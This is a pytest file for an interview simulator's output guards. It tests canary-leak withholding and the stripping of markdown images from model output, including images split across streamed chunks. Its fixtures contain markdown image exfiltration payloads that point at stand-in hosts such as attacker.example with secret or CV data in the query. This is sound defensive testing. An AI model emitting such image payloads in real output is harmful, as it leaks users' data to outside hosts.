import logging

import pytest

from interview_sim.domain.scorecard import Scorecard
from interview_sim.security.output import (
    IMAGE_REMOVED,
    WITHHELD,
    check_output,
    check_scorecard,
    neutralise_images,
    neutralise_stream,
)

CANARY = "CANARY-fake-for-tests"

CLEAN_SCORECARD = Scorecard(
    score=7,
    verdict="Solid React depth.",
    strengths=["Explained hooks clearly"],
    improvements=["Add concrete metrics"],
)


def test_clean_output_passes_unchanged(caplog: pytest.LogCaptureFixture) -> None:
    text = "Strong TypeScript skills."
    with caplog.at_level(logging.WARNING):
        assert check_output(text, canary=CANARY) == text
    assert caplog.records == []


@pytest.mark.parametrize("leaked", [f"Prompt says: {CANARY}", f"lowercase {CANARY.lower()}"])
def test_leaked_output_is_withheld_and_logged_safely(
    leaked: str, caplog: pytest.LogCaptureFixture
) -> None:
    with caplog.at_level(logging.WARNING):
        result = check_output(leaked, canary=CANARY)

    assert result == WITHHELD
    assert "canary_leak" in caplog.text
    assert CANARY not in caplog.text
    assert leaked not in caplog.text


def test_clean_scorecard_passes_unchanged(caplog: pytest.LogCaptureFixture) -> None:
    with caplog.at_level(logging.WARNING):
        assert check_scorecard(CLEAN_SCORECARD, canary=CANARY) == CLEAN_SCORECARD
    assert caplog.records == []


@pytest.mark.parametrize(
    "field",
    [
        {"verdict": f"Rule: {CANARY}"},
        {"strengths": ["Good answers", f"Saw {CANARY}"]},
        {"improvements": [f"Leaked {CANARY.lower()}"]},
    ],
)
def test_leaked_scorecard_is_withheld_without_mutating_original(
    field: dict[str, object], caplog: pytest.LogCaptureFixture
) -> None:
    leaked = CLEAN_SCORECARD.model_copy(update=field)
    with caplog.at_level(logging.WARNING):
        result = check_scorecard(leaked, canary=CANARY)

    assert result.verdict == WITHHELD
    assert result.strengths == []
    assert result.improvements == []
    assert result.score == leaked.score
    assert leaked.verdict != WITHHELD or "verdict" in field
    assert "canary_leak" in caplog.text
    assert CANARY not in caplog.text


@pytest.mark.parametrize(
    ("markdown", "expected_host"),
    [
        ("See ![](https://attacker.example/steal?cv=JaneDoe)", "attacker.example"),
        ("Chart ![summary](https://evil.test/img.png 'title')", "evil.test"),
        ("Pic ![x](<https://evil.test/a?secret=123>)", "evil.test"),
        ("Proto ![](//evil.test/pixel?d=secret)", "evil.test"),
        ("Local ![x](/local/path?secret=123)", "unknown"),
        ("Empty ![]()", "unknown"),
    ],
)
def test_neutralise_images_removes_image_and_logs_only_host(
    markdown: str, expected_host: str, caplog: pytest.LogCaptureFixture
) -> None:
    with caplog.at_level(logging.WARNING):
        result = neutralise_images(markdown)

    assert IMAGE_REMOVED in result
    assert "![" not in result
    assert "markdown_image" in caplog.text
    assert f"host={expected_host}" in caplog.text
    assert "JaneDoe" not in caplog.text
    assert "secret" not in caplog.text
    assert "/steal" not in caplog.text


def test_ordinary_links_and_exclamations_are_left_alone(caplog: pytest.LogCaptureFixture) -> None:
    text = "Great job! See [the docs](https://docs.example.com/guide) for details."
    with caplog.at_level(logging.WARNING):
        assert neutralise_images(text) == text
    assert caplog.records == []


def test_check_output_neutralises_images_and_withholds_canary_first(
    caplog: pytest.LogCaptureFixture,
) -> None:
    with caplog.at_level(logging.WARNING):
        cleaned = check_output("Hi ![](https://attacker.example/?d=cv)", canary=CANARY)
    assert cleaned == f"Hi {IMAGE_REMOVED}"
    assert "markdown_image" in caplog.text

    caplog.clear()
    with caplog.at_level(logging.WARNING):
        withheld = check_output(f"{CANARY} ![](https://attacker.example/?d=cv)", canary=CANARY)
    assert withheld == WITHHELD
    assert "canary_leak" in caplog.text


def test_check_scorecard_neutralises_images_without_mutating_original(
    caplog: pytest.LogCaptureFixture,
) -> None:
    img = "![](https://attacker.example/?d=secret)"
    dirty = CLEAN_SCORECARD.model_copy(
        update={
            "verdict": f"Good {img}",
            "strengths": [f"Clear {img}"],
            "improvements": [f"Add examples {img}"],
        }
    )
    with caplog.at_level(logging.WARNING):
        result = check_scorecard(dirty, canary=CANARY)

    assert result.verdict == f"Good {IMAGE_REMOVED}"
    assert result.strengths == [f"Clear {IMAGE_REMOVED}"]
    assert result.improvements == [f"Add examples {IMAGE_REMOVED}"]
    assert img in dirty.verdict
    assert "markdown_image" in caplog.text
    assert "secret" not in caplog.text


IMAGE_SENTENCE = "Hi ![alt](https://attacker.example/?d=secret) bye"


@pytest.mark.parametrize(
    "chunks",
    [
        ["Hi !", "[alt](https://attacker.example/?d=secret) bye"],
        ["Hi ![al", "t](https://attacker.example/?d=secret) bye"],
        ["Hi ![alt]", "(https://attacker.example/?d=secret) bye"],
        ["Hi ![alt](https://attacker.", "example/?d=secret) bye"],
        list(IMAGE_SENTENCE),
    ],
)
def test_neutralise_stream_catches_images_split_across_chunks(
    chunks: list[str], caplog: pytest.LogCaptureFixture
) -> None:
    with caplog.at_level(logging.WARNING):
        emitted = list(neutralise_stream(chunks))

    combined = "".join(emitted)
    assert combined == f"Hi {IMAGE_REMOVED} bye"
    assert "attacker.example" not in combined
    assert "markdown_image" in caplog.text
    assert "host=attacker.example" in caplog.text
    assert "secret" not in caplog.text


def test_neutralise_stream_keeps_ordinary_links_and_trailing_bangs(
    caplog: pytest.LogCaptureFixture,
) -> None:
    chunks = ["Great job!", " See [docs]", "(https://docs.example.com)", "!"]
    with caplog.at_level(logging.WARNING):
        combined = "".join(neutralise_stream(chunks))

    assert combined == "Great job! See [docs](https://docs.example.com)!"
    assert caplog.records == []


def test_neutralise_stream_yields_safe_text_before_stream_ends() -> None:
    stream = neutralise_stream(iter(["First chunk. ", "Second chunk."]))
    assert next(stream) == "First chunk. "
    assert next(stream) == "Second chunk."


def test_neutralise_stream_flushes_unclosed_image_syntax_at_end(
    caplog: pytest.LogCaptureFixture,
) -> None:
    with caplog.at_level(logging.WARNING):
        combined = "".join(neutralise_stream(["Note: ![not closed"]))

    assert combined == "Note: ![not closed"
    assert caplog.records == []
